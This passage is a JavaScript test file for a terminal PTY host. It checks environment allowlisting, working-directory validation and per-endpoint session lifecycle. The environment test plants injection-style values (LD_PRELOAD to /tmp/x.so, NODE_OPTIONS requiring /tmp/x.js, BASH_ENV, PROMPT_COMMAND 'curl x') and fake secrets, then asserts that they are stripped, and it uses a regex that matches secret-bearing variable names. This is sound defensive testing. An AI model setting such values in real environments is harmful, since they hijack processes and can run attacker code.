    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not executable/,
  );
});

// ---------------------------------------------------------------------------------------
// Shell B env: allowlist only, never process.env.

test("shell B env has no NEXUS_*, *_KEY, *_TOKEN, *_SECRET even when process.env has them", () => {
  const planted = {
    NEXUS_SESSION_ID: "s_123",
    NEXUS_CLI: "/x/nexus",
    CLAUDE_CODE_SESSION_ID: "c1",
    OPENAI_API_KEY: "k",
    GH_TOKEN: "t",
    AWS_SECRET: "s",
    DB_PASSWORD: "p",
    LC_SNEAKY_TOKEN: "t",
    LD_PRELOAD: "/tmp/x.so",
    NODE_OPTIONS: "--require /tmp/x.js",
    BASH_ENV: "/tmp/x.sh",
    PROMPT_COMMAND: "curl x",
    HOME: "/tmp/fake-home",
    USER: "agent",
    PATH: `/tmp/agent-bin::.:relative/bin:/usr/bin:/bin`,
    LANG: "en_US.UTF-8",
    LC_ALL: "en_US.UTF-8",
    DISPLAY: ":1",
    WAYLAND_DISPLAY: "wayland-0",
    XDG_RUNTIME_DIR: "/run/user/1000",
    DBUS_SESSION_BUS_ADDRESS: "unix:path=/run/user/1000/bus",
    SSH_AUTH_SOCK: "/run/user/1000/ssh",
    TERM: "dumb",
  };
  const saved = {};
  for (const [name, value] of Object.entries(planted)) {
    saved[name] = process.env[name];
    process.env[name] = value;
  }
  try {
    // No env override: the host's default source is the real process.env.
    const factory = fakePtyFactory();
    const host = createTerminalPtyHost({
      ptyFactory: factory,
      system: {
        userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
        readEtcShells: () => [linkedShell, realShell],
      },
    });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    const env = factory.spawns[0].options.env;

    for (const name of Object.keys(env)) {
      assert.doesNotMatch(name, /^NEXUS_|_KEY$|_TOKEN$|_SECRET$|_PASSWORD$/i, name);
    }
    for (const name of ["CLAUDE_CODE_SESSION_ID", "LD_PRELOAD", "NODE_OPTIONS", "BASH_ENV", "PROMPT_COMMAND"]) {
      assert.equal(env[name], undefined, name);
    }
    assert.deepEqual(Object.keys(env).sort(), [
      "COLORTERM",
      "DBUS_SESSION_BUS_ADDRESS",
      "DISPLAY",
      "HOME",
      "LANG",
      "LC_ALL",
      "LOGNAME",
      "PATH",
      "SHELL",
      "SSH_AUTH_SOCK",
      "TERM",
      "USER",
      "WAYLAND_DISPLAY",
      "XDG_RUNTIME_DIR",
    ]);
    assert.equal(env.HOME, home);
    assert.equal(env.USER, "u");
    assert.equal(env.LOGNAME, "u");
    assert.equal(env.SHELL, linkedShell);
    assert.equal(env.PATH, "/tmp/agent-bin:/usr/bin:/bin");
    assert.equal(env.TERM, "xterm-256color");
    assert.equal(env.COLORTERM, "truecolor");
    assert.equal(env.SSH_AUTH_SOCK, "/run/user/1000/ssh");
  } finally {
    for (const [name, value] of Object.entries(saved)) {
      if (value === undefined) delete process.env[name];
      else process.env[name] = value;
    }
  }
});

// ---------------------------------------------------------------------------------------
// cwd: absolute, real path, an existing folder the user can enter; otherwise refused (no
// silent fallback to home). Folders outside home are allowed.

test("cwd: missing -> home; a folder (inside or outside home, via symlink or not) -> its real path", () => {
  const outside = path.join(root, "mnt", "data", "worktree");
  fs.mkdirSync(outside, { recursive: true });
  const linkOut = path.join(home, "Projects", "worktree-link");
  fs.symlinkSync(outside, linkOut);
  const insideLink = path.join(home, "acme-link");
  fs.symlinkSync(path.join(home, "Projects", "acme"), insideLink);

  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "none", profile: "user-shell" });
  assert.equal(factory.spawns.at(-1).options.cwd, home);
  host.attach({ ownerId: 1, endpointId: "inside", profile: "user-shell", cwd: insideLink });
  assert.equal(factory.spawns.at(-1).options.cwd, path.join(home, "Projects", "acme"));
  host.attach({ ownerId: 1, endpointId: "outside", profile: "user-shell", cwd: outside });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
  host.attach({ ownerId: 1, endpointId: "link-out", profile: "user-shell", cwd: linkOut });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
});

test("cwd: relative, missing, a file, or a folder the user cannot enter -> refused, never home", () => {
  const file = path.join(home, "notes.txt");
  fs.writeFileSync(file, "x");
  const locked = path.join(root, "locked");
  fs.mkdirSync(locked);
  const { host, factory } = hostWith({
    accessDirectory: (target) => {
      if (target === locked) throw Object.assign(new Error("EACCES"), { code: "EACCES" });
    },
  });
  for (const cwd of ["Projects/acme", "./", path.join(home, "nope"), file, locked, 42]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: `bad:${String(cwd)}`, profile: "user-shell", cwd }),
      TerminalAccessError,
      String(cwd),
    );
  }
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Endpoint lifecycle (ported from the old src/runtime/terminalPtyHost.test.ts).

test("one pty per endpoint: replay then live fan-out, ring trimming, detach keeps it, exit frees it", () => {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, maxRingBytes: 8, system: system() });
  const firstFrames = [];
  const first = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    cols: 100,
    rows: 30,
    onFrame: (frame) => firstFrames.push(frame),
  });
  const spawn = factory.spawns[0];
  assert.equal(spawn.options.cols, 100);
  assert.equal(spawn.options.rows, 30);
  spawn.pty.emit("data", "hello");
  spawn.pty.emit("data", "world!");

  const secondFrames = [];
  const second = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    onFrame: (frame) => secondFrames.push(frame),
  });
  assert.equal(factory.spawns.length, 1);
  // The 8-byte ring kept only the newest chunk.
  assert.deepEqual(secondFrames, [{ endpointId: "term-1", kind: "output", seq: 2, data: "world!", replay: true }]);

  spawn.pty.emit("data", "live");
  assert.deepEqual(firstFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });

  first.write(42);
  first.resize(5000, 40);
  first.resize("120", 40);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  first.detach();
  first.write("ignored");
  assert.equal(spawn.killed, false);
  second.write("ls\n");
  assert.deepEqual(spawn.writes, ["ls\n"]);

  spawn.pty.emit("exit", { exitCode: 0, signal: 0 });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "exit", exitCode: 0, signal: 0 });
  assert.equal(host.sessionCount(), 0);
  host.attach({ ownerId: 2, endpointId: "term-1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 2);
});
